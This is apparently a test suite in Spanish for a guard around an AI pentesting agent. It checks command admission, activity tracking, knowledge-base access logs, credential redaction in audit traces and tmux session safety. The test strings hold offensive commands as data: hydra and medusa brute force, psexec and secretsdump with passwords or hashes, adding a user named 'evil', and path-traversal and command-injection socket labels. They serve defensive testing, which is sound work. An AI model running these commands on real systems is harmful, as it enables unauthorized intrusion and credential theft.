  ok(admitChange("aggressive", "medusa -h 203.0.113.9 -u root -P p.txt -M ssh", [], now, true).action === "block", "AC04: brute-force sin autorización bloqueado en ambos modos");
  req("REQ-ADM-011");
  // headless: a required confirmation becomes an explanatory block, never a hang
  ok(admitChange("default", "useradd bob 192.0.2.10", auth, now, false).action === "block", "AC04: sin TUI, confirmación → bloqueo explicativo");

  req("REQ-ACT-001");
  // ── AC05 activity-lifecycle ──
  const a = newActivity(0);
  ok(projectActivity(a, 0).state === "idle", "AC05: sin actividad = inactivo");
  onToolStart(a, "x1", "bash", 1000);
  ok(projectActivity(a, 4000).state === "tool-running" && projectActivity(a, 4000).durationMs === 3000, "AC05: duración sigue el reloj real");
  onToolStart(a, "x2", "grep", 2000);
  ok(projectActivity(a, 5000).concurrent === 2, "AC05: concurrencia cuenta operaciones simultáneas");
  onToolWaiting(a, "x1");
  ok(projectActivity(a, 6000).state === "waiting", "AC05: esperando resultado es un estado propio");
  onToolEnd(a, "x1", "blocked"); onToolEnd(a, "x2", "error");
  ok(a.inflight.size === 0 && projectActivity(a, 7000).state === "idle", "AC05: fallo/bloqueo retira la operación");
  req("REQ-ACT-002");
  // completion contrast: blocked/error do NOT count as completed; only an "ok" end does.
  ok(a.completed === 0 && a.lastOutcome === "error", "AC05: bloqueo/error no se cuentan como completado");
  onToolStart(a, "x3", "read", 8000); onToolEnd(a, "x3", "ok");
  ok(a.completed === 1 && a.lastOutcome === "ok", "AC05: una finalización real sí se cuenta como completada");
  // Un fin SIN inicio correspondiente (guard cargado a mitad de una tool, evento no visto) no debe
  // inflar el conteo de completadas.
  const aEnd = newActivity(0); onToolEnd(aEnd, "ghost", "ok");
  ok(aEnd.completed === 0, "AC05: fin sin inicio correspondiente no cuenta como completado");
  req("REQ-ACT-003");
  // Backstop: if ends are ever dropped, inflight stays bounded (oldest evicted beyond the cap) and a
  // single long-running tool is never false-expired. 70 starts with no end → capped at 64, newest kept.
  const aCap = newActivity(0);
  for (let i = 0; i < 70; i++) onToolStart(aCap, `c${i}`, "bash", i);
  ok(aCap.inflight.size === 64, "AC05: inflight acotado (cap) ante ends perdidos");
  ok(!aCap.inflight.has("c0") && aCap.inflight.has("c69"), "AC05: se evicta el más viejo, se conserva el más reciente");

  req("REQ-ACT-004");
  // ── AC06 compact-view-invariance ──
  const rec = { tool: "bash", output: "salida de prueba numero ".repeat(30) };
  const snapshot = rec.output;
  const cv = compactView(rec, 100);
  ok(cv.expandable && cv.preview.length <= 101, "AC06: colapsar acota sin pedir otro modelo");
  ok(rec.output === snapshot, "AC06: el registro original de la tool no se modifica");
  ok(compactView({ tool: "x", output: "corto" }, 100).preview === "corto", "AC06: contenido corto se conserva íntegro");

  req("REQ-KB-001");
  // ── AC07 kb-access-evidence ──
  const repo = "/repo";
  const real = (p: string) => p.replace("/repo/kb/link.md", "/repo/kb/tools/real.md"); // symlink resolver double
  const kb = newKbLog(0);
  recordKb(kb, repo, real, "read", "kb/tools/nmap.md", 10, "main", { range: "1-40" });
  recordKb(kb, repo, real, "read", "kb/tools/nmap.md", 11, "main", { range: "1-40" }); // repeat read → not a new unique
  recordKb(kb, repo, real, "grep", "kb/techniques/adcs.md", 12, "main"); // search match ≠ read
  recordKb(kb, repo, real, "ls", "kb/payloads", 13, "main"); // listing a dir ≠ reading it
  recordKb(kb, repo, real, "read", "kb/link.md", 14, "main", { truncated: true }); // symlink resolved, truncated
  recordKb(kb, repo, real, "read", "engagements/x/notes.md", 15, "main"); // NOT under kb/ → ignored
  const sum = kbSummary(kb);
  ok(sum.uniqueFilesRead === 1, "AC07: repetir una lectura no infla archivos únicos");
  ok(sum.totalQueries === 5 && sum.byType.search === 1 && sum.byType.list === 1 && sum.byType.truncated === 1, "AC07: distingue lectura/búsqueda/listado/truncado y cuenta consultas");
  ok(kb.accesses[0].range === "1-40" && kb.accesses.every((x) => x.path.startsWith("kb/")), "AC07: conserva rango real y atribuye sólo rutas kb/ (symlink resuelto)");
  ok(kbAttribute(repo, real, "kb/link.md") === "kb/tools/real.md", "AC07: symlink se resuelve antes de atribuir");

  req("REQ-KB-002");
  // ── AC08 kb-coverage-and-session-isolation ──
  ok(recordKb(kb, repo, real, "bash", "kb/tools/nmap.md", 20, "main") === null, "AC08: el tool de lectura no se dispara para bash (la ruta de comando es aparte)");
  ok(KB_COVERAGE.uninstrumented.includes("subagentes") && KB_COVERAGE.instrumented.includes("read"), "AC08: cobertura declarada explícita");

  req("REQ-KB-003");
  // ── KB leída vía comando shell (bash/session) — cierra el gap de cobertura que pedía el operador ──
  const kbc = newKbLog(0);
  const realc = (p: string) => p; // realpath identidad (las rutas ya quedan bajo /repo/kb)
  recordKbFromCommand(kbc, "/repo", realc, "cd /x && cat kb/tools/nmap.md", 30, "main");           // lectura
  recordKbFromCommand(kbc, "/repo", realc, "grep -r useradd kb/techniques/adcs.md", 31, "main");   // búsqueda
  recordKbFromCommand(kbc, "/repo", realc, "echo kb/tools/x.md > /tmp/z", 32, "main");              // echo no es lectura → ignorado
  recordKbFromCommand(kbc, "/repo", realc, "cat engagements/x/loot.txt", 33, "main");              // no es kb/ → ignorado
  const sumc = kbSummary(kbc);
  ok(sumc.uniqueFilesRead === 1 && sumc.byType.search === 1 && sumc.totalQueries === 2, "KB-bash: cat cuenta lectura y grep búsqueda; echo y no-kb se ignoran");
  req("REQ-KB-004");
  // ── Vista KB (alt+k): el contador suelto no es auditable; el detalle lista QUÉ archivos ──
  const kf = kbFiles(kb);
  ok(kf.length === 4, "KB-vista: una fila por archivo, no por acceso (nmap.md leído 2 veces = 1 fila)");
  ok(kf[0].path === "kb/tools/nmap.md" && kf[0].n === 2, "KB-vista: agrupa y cuenta los accesos del archivo");
  ok(kf.every((f, i) => i === 0 || f.type !== "read" || kf[i - 1].type === "read"), "KB-vista: los leídos van primero");
  const kvl = kbViewLines(kb).join("\n");
  ok(kvl.includes("kb/tools/nmap.md") && kvl.includes("kb/techniques/adcs.md"), "KB-vista: muestra los NOMBRES de los archivos");
  ok(!kvl.includes("engagements/"), "KB-vista: lo que no es kb/ nunca aparece");
  ok(kbViewLines(newKbLog(0)).join("\n").includes("todavía no se tocó"), "KB-vista: log vacío no inventa filas");

  req("REQ-ADM-012");
  // ── Traza de decisiones: índice auditable, NO almacén de secretos ──
  const smb = "smbclient //10.0.0.5/Web -U 'corp.example/svc.user%S3cretPass_431012284' -c 'put gk.ps1'";
  ok(!redactCommand(smb).includes("S3cretPass_431012284") && redactCommand(smb).includes("smbclient"), "traza: tapa la credencial de -U user%pass y conserva el comando");
  ok(!redactCommand("psexec.py corp/admin:Sup3rP@ss@10.0.0.5").includes("Sup3rP"), "traza: tapa dom/user:pass@host");
  ok(!redactCommand("hydra -l a -P /tmp/rock.txt 10.0.0.5").includes("rock.txt"), "traza: tapa el valor de -P");
  ok(redactCommand("x".repeat(400)).length <= 180, "traza: el comando va truncado (índice, no volcado)");
  // GAP-44/GAP-25: formas corrientes de credencial; ningún fragmento del secreto llega a la traza
  const LEAK = /S3|Pw|Passw0rd1|NewPass9|31d6/;
  for (const c of [
    "net user evil Passw0rd1 /add", "curl -u admin:S3cretPw http://10.0.0.9/", "mysql -uroot -pS3cretPw -h 10.0.0.9",
    "echo 'root:NewPass9' | chpasswd", "PGPASSWORD=S3cretPw psql -h 10.0.0.9", "Password=S3cretPw x",
    "xfreerdp /u:admin /p:S3cretPw /v:10.0.0.9", 'smbclient //h/s -U "dom/user%S3cret Pw"', "smbclient //h/s -Udom/user%S3cretPw",
    "smbclient //h/s --user=dom/user%S3cretPw", "smbclient //h/s -U user%S3%cretPw", "psexec.py user:S3cretPw@10.0.0.9",
    "psexec.py 'corp/user:S3cret Pw@10.0.0.9'", "psexec.py corp/user:S3@cretPw@10.0.0.9", "hydra -l a -PS3cretPw ssh://10.0.0.9",
    "hydra -l a -P S3cret\\ Pw h", "sshpass -p 'S3cret Pw' ssh u@10.0.0.9", "curl ftp://bob:S3cretPw@10.0.0.9/x",
    "secretsdump.py -hashes :31d6cfe0d16ae931 corp/u@10.0.0.9", "nxc smb 10.0.0.9 -u a -H 31d6cfe0d16ae931", "tool --password=S3cretPw",
  ]) ok(!LEAK.test(redactCommand(c)), `traza: sin fragmento de credencial en «${c}» → «${redactCommand(c)}»`);
  // revisión de GAP-45: un CR entre el flag y su valor separa tokens (borrarlo antes los fundía y el valor salía en claro)
  for (const c of ["mysql --password\rS3cretPw -h 10.0.0.9", "net user bob\rPassw0rd1", "curl -H\r'X-Auth: S3cretPw' http://10.0.0.9/"])
    ok(!LEAK.test(redactCommand(c)) && !/[\r\n]/.test(redactCommand(c)), `traza: un CR entre flag y valor no deja el secreto en claro ${JSON.stringify(c)} → «${redactCommand(c)}»`);
  // revisión del merge de la spec 008: un `\` seguido de blanco (continuación `\<LF>`, `\ `, `\<TAB>`) y los blancos que stripControl
  // borra (VT, FF, U+2028, U+2029, U+FEFF) se leen de las dos formas — ¿separan tokens o no? — y lo que tapa cualquiera de las dos no sale
  for (const c of ["hydra -l admin \\\n  -p S3cretPw ssh://10.0.0.9", "sshpass \\\r\n -p 'S3cret Pw' ssh u@10.0.0.9", "mysql -h 10.0.0.9 \\\n--password S3cretPw", "smbclient //h/s \\\r -U 'dom/user%S3cretPw'",
    "hydra -l admin \\  -p S3cretPw h", "hydra -l admin \\\t-p S3cretPw h", "tool x \\ -p S3cretPw", "mysql -pS3cret\\\nPw -h 10.0.0.9", "tool --password=S3cret\\\nPw x", "tool -p S3cret\\\n  Pw",
    "p\x0bassword=S3cretPw", "tool --password\x0bS3cretPw", "password=S3cret\x0cPw x", "pass\u2028word=S3cretPw", "tool --password=S3\u2029cretPw", "tool pass\ufeffword=S3cretPw", "tool --password\ufeffS3cretPw"])
    ok(!LEAK.test(redactCommand(c)) && /^(?:hydra|sshpass|mysql|smbclient|tool|p|pass|\[REDACTED\])/.test(redactCommand(c)), `traza: un separador ambiguo no deja el secreto en claro ${JSON.stringify(c)} → «${redactCommand(c)}»`);
  // dos formas que origin/main tapaba y el tokenizador no: `--p`/`--P`/`--H` como flag de secreto, y `-U` con basura pegada delante
  for (const c of ["evil-winrm -i 10.0.0.9 -u a --p S3cretPw", "tool --P S3cretPw x", "nxc smb 10.0.0.9 -u a --H 31d6cfe0d16ae931", "smbclient \x1b]0;t\x07-U 'dom/user%S3cretPw' //h/s", "smbclient \u00ad-U dom/user%S3cretPw //h/s"])
    ok(!LEAK.test(redactCommand(c)) && redactCommand(c).includes("[REDACTED]"), `traza: sin fragmento de credencial en ${JSON.stringify(c)} → «${redactCommand(c)}»`);
  ok(redactCommand("curl -s \\\n  -H 'X-Auth: S3cretPw' \\\n  http://10.0.0.9/a") === "curl -s -H [REDACTED] http://10.0.0.9/a" && redactCommand("nmap -p 80,443 \\\n 10.6.6.6") === "nmap -p 80,443 10.6.6.6",
    "traza: un comando partido en líneas con `\\` conserva lo que sigue al secreto y los puertos");
  for (const c of ["hydra -l a -p \\\n 123456 h", "hydra -l a -p 1234\\\n5678 h", "hydra -l a -p 1234\\\n  5678 h", "mysql -uroot -p1234\\\r\n5678", "mysql -uroot -p123456\\\n",
    "hydra -l a -p \u061c123456 h", "hydra -l a -p 1234\u200b5678 h", "mysql -uroot -p1234\u202e5678"])
    ok(!/1234|5678|123456/.test(redactCommand(c)), `traza: unos dígitos tras -p con una continuación o un carácter invisible pegado no cuentan como puertos ${JSON.stringify(c)} → «${redactCommand(c)}»`);
  ok(redactCommand("cat my\\ file.txt") === "cat my\\ file.txt" && redactCommand("reg save HKLM\\SAM C:\\Temp\\sam") === "reg save HKLM\\SAM C:\\Temp\\sam" && redactCommand("foo\\\\\n-p S3cretPw") === "foo\\\\ -p [REDACTED]",
    "traza control: un espacio escapado, una ruta con `\\` y un `\\\\` antes de un salto de línea no cambian de lectura");
  ok(redactCommand("hydra -l admin p\x0bassword=S3cretPw ssh://10.0.0.9") === "hydra -l admin [REDACTED]", "traza: si las dos lecturas no redactan igual queda sólo el prefijo de tokens que comparten");
  // controles: lo que no es secreto se conserva (la traza sigue siendo legible)
  ok(redactCommand("curl -u admin:S3cretPw http://10.0.0.9/").includes("admin") && redactCommand("mysql -uroot -h 10.0.0.9").includes("-uroot"), "traza: el usuario se conserva");
  ok(redactCommand("nmap -Pn -sT 10.6.6.6") === "nmap -Pn -sT 10.6.6.6" && redactCommand("curl http://10.0.0.9:8080/a") === "curl http://10.0.0.9:8080/a", "traza: un comando sin credenciales no se altera");
  // decisión del operador (2026-11-12): los puertos tras -p se ven en la traza, aunque una contraseña numérica tenga la misma forma
  for (const c of ["nmap -p445,139 -Pn -sV 10.6.6.6", "nmap -p- --min-rate 1000 10.6.6.6", "nmap -p 80,443 10.6.6.6", "hydra -l admin -p123456 ssh://10.6.6.6"])
    ok(redactCommand(c) === c, `traza: -p con forma de puertos no se tapa «${c}» → «${redactCommand(c)}»`);
  ok(redactCommand("scp loot.txt u@10.0.0.9:/tmp/x").includes("/tmp/x") && redactCommand("net user evil /add").includes("/add"), "traza: user@host:ruta y net user sin contraseña no se tapan");
  const al = JSON.parse(auditLine(0, "aggressive", "bash", "auto-aprobado", "binary-upload", smb));
  ok(al.action === "auto-aprobado" && al.cls === "binary-upload" && al.mode === "aggressive" && al.tool === "bash", "traza: la línea JSONL registra modo/tool/acción/clase");
  ok(!al.cmd.includes("S3cretPass_431012284"), "traza: la línea escrita a disco no lleva la credencial");

  req("REQ-KB-005");
  const kbOther = newKbLog(100); // a different session's log is a separate object — never merged
  ok(kbSummary(kbOther).totalQueries === 0 && kbSummary(kb).totalQueries === 5, "AC08: aislamiento de sesión (logs no se mezclan)");

  // ── AC09 tmux-ownership-and-server ──
  req("REQ-TMUX-001");
  const reg = newRegistry();
  registerShell(reg, { name: "listener", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  ok(isOwn(reg, "srvA", "listener") === true, "AC09: shell propia verificada reconocida");
  ok(isOwn(reg, "srvB", "listener") === false, "AC09: mismo nombre en otro servidor no se confunde");
  ok(isOwn(reg, "srvA", "otra") === false, "AC09: sesión ajena no aparece como propia");

  // ── AC10 tmux-operation-results-and-collision ──
  req("REQ-TMUX-002");
  ok(creationResult(true).proceed === false && creationResult(true).result!.note.includes("no se crea"), "AC10: colisión no mata la sesión existente");
  ok(creationResult(false).proceed === true, "AC10: sólo una sesión confirmada-ausente se crea");
  ok(creationResult({ error: "timeout" }).proceed === false, "AC10: verificación incierta no crea");
  ok(createdResult(false).ok === false && createdResult(true).ok === true, "AC10: creación sin verificar no declara éxito");
  ok(killResult(true).ok === false && killResult(false).ok === true, "AC10: cierre sin verificar no declara éxito");

  // ── AC11 tmux-refresh ── (synthetic clock + driver)
  req("REQ-TMUX-003");
  type Call = { op: string; name: string; pid?: string };
  const makeDriver = (alive: (n: string) => AliveResult, server: string | null = "srvA"): TmuxDriver & { calls: Call[] } => {
    const calls: Call[] = [];
    return {
      calls,
      serverId() { calls.push({ op: "serverId", name: "" }); return server; },
      alive(n, _s, pid) { calls.push({ op: "alive", name: n, pid }); return alive(n); },
      currentProcess(n) { calls.push({ op: "currentProcess", name: n }); return "bash"; },
      capture(n) { calls.push({ op: "capture", name: n }); return "output"; },
    };
  };
  const reg2 = newRegistry();
  registerShell(reg2, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  refreshShells(reg2, makeDriver(() => true), 1000);
  ok(reg2.shells[0].state === "open", "AC11: refresco con sesión viva = abierta");
  refreshShells(reg2, makeDriver(() => false), 4000); // external close within 5s window
  ok(reg2.shells[0].state === "closed", "AC11: cierre externo detectado dentro del plazo");
  const reg3 = newRegistry();
  registerShell(reg3, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  refreshShells(reg3, makeDriver(() => ({ error: "timeout" })), 1000);
  ok(reg3.shells[0].state === "unknown" && reg3.shells[0].lastValidCheck === 0, "AC11: timeout = desconocido y conserva última comprobación válida");
  const reg4 = newRegistry();
  registerShell(reg4, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  refreshShells(reg4, makeDriver(() => true, null), 1000);
  ok(reg4.shells[0].state === "unknown", "AC11: sin servidor tmux = desconocido (no falso vacío)");
  const reg5 = newRegistry();
  registerShell(reg5, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  refreshShells(reg5, makeDriver(() => true), 1000); // open @1000, lastValid=1000
  refreshShells(reg5, makeDriver(() => ({ error: "timeout" })), 2000); // 2000-1000=1000 < 5s → aún desconocido
  ok(reg5.shells[0].state === "unknown", "AC11: timeout reciente = desconocido (dentro de la ventana)");
  refreshShells(reg5, makeDriver(() => ({ error: "timeout" })), 7000); // 7000-1000=6000 ≥ 5s → datos viejos
  ok(reg5.shells[0].state === "stale" && reg5.shells[0].lastValidCheck === 1000, "AC11: timeout tras ventana = stale (datos desactualizados), conserva última válida");
  const regErr = newRegistry();
  registerShell(regErr, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  refreshShells(regErr, makeDriver(() => ({ error: "denied" })), 9000);
  ok(regErr.shells[0].state === "error", "AC11: error duro (permiso) ≠ stale/unknown");

  // #4/AC09: the refresher probes by the recorded SESSION ID, not the name — so a stranger that
  // re-takes the name (its $N differs) is NOT seen as our open shell (a name is not identity).
  req("REQ-TMUX-004");
  const regId = newRegistry();
  registerShell(regId, { name: "listener", serverId: "srvA", sessionId: "$7", paneId: "%7", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const drvId = makeDriver(() => true);
  refreshShells(regId, drvId, 1000);
  ok(drvId.calls.some((c) => c.op === "alive" && c.name === "$7"), "#4: el refresher sondea por SESSION ID ($7), no por nombre");
  ok(!drvId.calls.some((c) => c.op === "alive" && c.name === "listener"), "#4: el refresher NO sondea por el nombre (un nombre reusado no es identidad)");
  const regQ = newRegistry();
  registerShell(regQ, { name: "nm", serverId: "srvA", sessionId: "?", paneId: "?", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const drvQ = makeDriver(() => true);
  refreshShells(regQ, drvQ, 1000);
  ok(!drvQ.calls.some((c) => c.op === "alive"), "#4: sessionId '?' → NO se sondea por nombre (no se arriesga false-open de un extraño)");
  ok(regQ.shells[0].state === "unknown", "#4: sessionId '?' → estado unknown (identidad no verificable)");
  // #1b (panel side): the refresher forwards the recorded serverPid so the driver can reject a reused
  // id after a server restart (the live liveDriver does the #{pid} compare; here we prove it is passed).
  const regPid = newRegistry();
  registerShell(regPid, { name: "p", serverId: "srvA", serverPid: "4242", sessionId: "$7", paneId: "%7", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  const drvPid = makeDriver(() => true);
  refreshShells(regPid, drvPid, 1000);
  ok(drvPid.calls.some((c) => c.op === "alive" && c.pid === "4242"), "#1b: el refresher pasa el serverPid al driver (fija la instancia del server)");

  // liveShellAlive: pure decisión de las dos sondas de identidad (usada por la liveDriver del guard).
  // Antes era lógica sólo-en-vivo; ahora es gate-testeable. Invariante clave: una sonda transitoria en
  // CUALQUIERA de las dos (timeout/denied) se preserva (unknown/stale/error), NUNCA se vuelve falso-cerrado.
  req("REQ-TMUX-005");
  const isErr = (a: AliveResult, e: string) => typeof a === "object" && a.error === e;
  ok(liveShellAlive("ok") === true, "liveShellAlive: has-session ok, sin pid → viva");
  ok(liveShellAlive("gone") === false, "liveShellAlive: has-session 'gone' → no viva (cerrada)");
  ok(isErr(liveShellAlive("timeout"), "timeout"), "liveShellAlive: has-session timeout → timeout (no cerrada)");
  ok(isErr(liveShellAlive("denied"), "denied"), "liveShellAlive: has-session denied → error");
  ok(liveShellAlive("ok", "match") === true, "liveShellAlive: pid coincide → viva (misma instancia)");
  ok(liveShellAlive("ok", "mismatch") === false, "liveShellAlive: pid NO coincide → no viva (extraño reusó el id)");
  ok(liveShellAlive("ok", "gone") === false, "liveShellAlive: la sesión desapareció entre sondas → cerrada");
  ok(isErr(liveShellAlive("ok", "timeout"), "timeout"), "liveShellAlive: TIMEOUT en la 2ª sonda (pid) → timeout, NO falso-cerrado (el bug corregido)");
  ok(isErr(liveShellAlive("ok", "denied"), "denied"), "liveShellAlive: denied en la 2ª sonda → error, NO falso-cerrado");

  // pruneClosedShells: a shell closed long enough ago is dropped (bounded registry); a recently
  // closed one and any non-closed one are kept, so the open count is never affected.
  req("REQ-TMUX-006");
  const regP = newRegistry();
  registerShell(regP, { name: "viva", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  registerShell(regP, { name: "recien", serverId: "srvA", sessionId: "$2", paneId: "%2", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  registerShell(regP, { name: "vieja", serverId: "srvA", sessionId: "$3", paneId: "%3", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  regP.shells[1].state = "closed"; regP.shells[1].lastValidCheck = 95000; // closed 5s ago (within grace)
  regP.shells[2].state = "closed"; regP.shells[2].lastValidCheck = 80000; // closed 20s ago (past grace)
  ok(pruneClosedShells(regP, 100000, 10000) === 1, "prune: sólo la cerrada fuera de la gracia se elimina");
  ok(regP.shells.map((s) => s.name).join(",") === "viva,recien", "prune: conserva viva y cerrada reciente, descarta la vieja");
  ok(pruneClosedShells(newRegistry(), 100000) === 0, "prune: registro vacío no rompe");

  // ── AC09 multi-servidor: identidad = servidor + nombre (un mismo nombre en 2 sockets ≠ misma shell) ──
  req("REQ-TMUX-001");
  const regMS = newRegistry();
  registerShell(regMS, { name: "foo", serverId: "/tmp/sockA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  registerShell(regMS, { name: "foo", serverId: "/tmp/sockB", sessionId: "$9", paneId: "%9", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  ok(regMS.shells.length === 2, "AC09: mismo nombre en 2 servidores = 2 entradas distintas (no se funden)");
  ok(isOwn(regMS, "/tmp/sockA", "foo") && isOwn(regMS, "/tmp/sockB", "foo"), "AC09: cada (servidor,nombre) es propio por separado");

  // ── AC09 socket safety: a caller socket is a LABEL, never a path (tmux -S <path> destroys files) ──
  req("REQ-TMUX-007");
  ok(validSocketLabel(undefined), "AC09: socket ausente = servidor default (válido)");
  ok(validSocketLabel("gekko-ops") && validSocketLabel("srvA") && validSocketLabel("a_b-c@d"), "AC09: etiquetas simples válidas");
  ok(!validSocketLabel("/tmp/victim.txt"), "AC09: ruta absoluta rechazada (no puede destruir un archivo via -S)");
  ok(!validSocketLabel("../../etc/passwd"), "AC09: traversal rechazado");
  ok(!validSocketLabel("a.b") && !validSocketLabel("a/b"), "AC09: '.' y '/' rechazados (no escapa su dir ni suplanta socket_path)");
  ok(!validSocketLabel("-S") && !validSocketLabel("-rf"), "AC09: etiqueta con '-' inicial rechazada (option-injection)");
  ok(!validSocketLabel("") && !validSocketLabel("a".repeat(65)), "AC09: vacía y >64 chars rechazadas");
  // Un reinicio de pi vacía `owned`: el listado debe sondear igual los sockets etiquetados del dir,
  // o las sesiones sobrevivientes quedan INVISIBLES en vez de aparecer como "no atribuidas".
  req("REQ-TMUX-008");
  const probe = socketsToProbe([], ["gekko-ops", "..", "a/b", "", "-rf"]);
  ok(probe.length === 2 && probe[0] === undefined && probe[1] === "gekko-ops", "AC09: tras reinicio se sondean los sockets etiquetados del dir (basura/no-etiquetas descartadas)");
  ok(socketsToProbe(["gekko-ops"], ["gekko-ops"]).length === 2, "AC09: socket propio y del dir no se duplican en el sondeo");
  ok(socketsToProbe([], []).length === 1, "AC09: sin sockets etiquetados se sondea sólo el servidor default");

  // ── AC12 tmux-observation-only ──
  req("REQ-TMUX-009");
  const dvr = makeDriver(() => true);
  const regO = newRegistry();
  registerShell(regO, { name: "s", serverId: "srvA", sessionId: "$1", paneId: "%1", piSessionId: "pi-1", createdAt: 0, lastInteraction: 0, owner: "gekko-session" });
  ok(captureOwn(regO, dvr, "srvB", "s") === null, "AC12: no captura salida de una shell que no es propia");
  ok(captureOwn(regO, dvr, "srvA", "s") === "output", "AC12: detalle sólo de shell propia por acción explícita");

  // ── El texto del modelo nunca es sintaxis de tmux: los `;` finales viajan como argumentos `\;` ──
  // (hallado en la validación en vivo de la spec 010: `pwd ;` fallaba con "unknown command: Enter")
  req("REQ-TMUX-010");
  const BS = String.fromCharCode(92);
  ok(JSON.stringify(sendKeysText("pwd")) === JSON.stringify(["pwd"]), "REQ-TMUX-010: sin `;` final el texto es un solo argumento, intacto");
  ok(JSON.stringify(sendKeysText("a ; b")) === JSON.stringify(["a ; b"]), "REQ-TMUX-010: un `;` en medio no se toca");
  ok(JSON.stringify(sendKeysText("pwd ;")) === JSON.stringify(["pwd ", BS + ";"]), "REQ-TMUX-010: el `;` final sale como argumento `\\;` propio");
  ok(JSON.stringify(sendKeysText("a;;")) === JSON.stringify(["a", BS + ";", BS + ";"]), "REQ-TMUX-010: cada `;` final es un argumento");
  ok(JSON.stringify(sendKeysText(";")) === JSON.stringify([BS + ";"]), "REQ-TMUX-010: un `;` solo no deja un argumento vacío delante");
  const findCmd = `find . -exec rm {} ${BS};`;
  ok(JSON.stringify(sendKeysText(findCmd)) === JSON.stringify([`find . -exec rm {} ${BS}`, BS + ";"]), "REQ-TMUX-010: en `-exec … \\;` la barra del modelo se conserva en el cuerpo");
  for (const t of ["pwd ;", "a;;", ";", findCmd, "x" + BS, "", "echo uno ; echo dos ;"]) {
    const args = sendKeysText(t);
    ok(args.every((a, i) => !a.endsWith(";") || a === BS + ";") && args.map((a) => (a === BS + ";" ? ";" : a)).join("") === t,
      `REQ-TMUX-010: ningún argumento termina en \`;\` sin escapar y juntos reconstruyen el texto (${JSON.stringify(t)})`);
  }

  // ── spec 011: espejo escribible de shells (REQ-TMUX-011 a 014) ──
  const mi: MirrorInput = { created: true, inTmux: true, tui: true, enabled: true, socketPath: "/tmp/tmux-1000/default", sessionId: "$7" };
  req("REQ-TMUX-011");
  ok(mirrorDecision(mi).open && mirrorDecision(mi).reason === "", "REQ-TMUX-011: con todo en regla el espejo abre y no hay motivo");
  ok(mirrorDecision({ ...mi, enabled: undefined }).open, "REQ-TMUX-011: el check sin valor (runtime viejo) cuenta como tildado");
  for (const [patch, why] of [[{ created: false }, "creación"], [{ inTmux: false }, "tmux"], [{ tui: false }, "TUI"], [{ enabled: false }, "check"],
    [{ socketPath: undefined }, "socket"], [{ socketPath: "" }, "socket"], [{ socketPath: "?" }, "socket"], [{ socketPath: "rel/sock" }, "socket"],
    [{ sessionId: "" }, "id"], [{ sessionId: "7" }, "id"], [{ sessionId: "$" }, "id"], [{ sessionId: "$7;kill-server" }, "id"], [{ sessionId: "name" }, "id"]] as [Partial<MirrorInput>, string][]) {
    const d = mirrorDecision({ ...mi, ...patch });
    ok(!d.open && d.reason !== "", `REQ-TMUX-011: ${JSON.stringify(patch)} no abre y da motivo (${d.reason})`);
  }
  ok(mirrorDecision({ ...mi, toolbox: true } as MirrorInput).open && mirrorDecision({ ...mi, toolbox: true } as MirrorInput).reason === "", "REQ-TMUX-011: el modo toolbox ya no es un motivo (spec 014): una propiedad `toolbox` de un llamador viejo no cambia la decisión");
  ok(mirrorDecision({ ...mi, created: false, sessionId: "x" }).reason === mirrorDecision({ ...mi, created: false }).reason, "REQ-TMUX-011: el motivo es el de la PRIMERA condición que falla");
  const wa = mirrorWindowArgs("recon", "/tmp/tmux-1000/default", "$7");
  ok(JSON.stringify(wa) === JSON.stringify(["new-window", "-d", "-P", "-F", "#{window_id}", "-n", "sh-recon", "--", "env", "TMUX=", "tmux", "-S", "/tmp/tmux-1000/default", "attach", "-t", "$7"]), "REQ-TMUX-011: el argv del espejo es exactamente el contratado");
  ok(wa.includes("-S") && wa.includes("-d") && !wa.includes("-r") && wa.length === 16, "REQ-TMUX-011: lleva -S y -d, nunca -r, y cada elemento es un argumento propio");
  ok(wa[wa.indexOf("-S") + 1] === "/tmp/tmux-1000/default" && wa[wa.indexOf("attach") + 2] === "$7", "REQ-TMUX-011: -S va con el socket capturado y attach apunta al id");
  req("REQ-TMUX-017");
  const CID = "0123456789abcdef".repeat(4);
  const wc = mirrorWindowArgs("recon", "/work/eng/acme/.gekko-sockets/s1", "$7", CID);
  ok(JSON.stringify(wc) === JSON.stringify(["new-window", "-d", "-P", "-F", "#{window_id}", "-n", "sh-recon", "--", "docker", "exec", "-it", CID, "tmux", "-S", "/work/eng/acme/.gekko-sockets/s1", "attach", "-t", "$7"]), "REQ-TMUX-017: con contenedor el argv de la ventana es exactamente `docker exec -it <ID> tmux -S <socket> attach -t <id>`");
  ok(wc.indexOf("docker") < wc.indexOf("tmux") && wc.indexOf("tmux") === wc.lastIndexOf("tmux") && !wc.includes("env") && !wc.includes("TMUX=") && wc[wc.indexOf("--") + 1] === "docker", "REQ-TMUX-017: el cliente de tmux va DESPUÉS de `docker exec`: nunca un tmux del host apuntando a un socket del contenedor");
  ok(JSON.stringify(mirrorWindowArgs("recon", "/tmp/tmux-1000/default", "$7", undefined)) === JSON.stringify(wa), "REQ-TMUX-017: sin contenedor el argv es el de siempre");
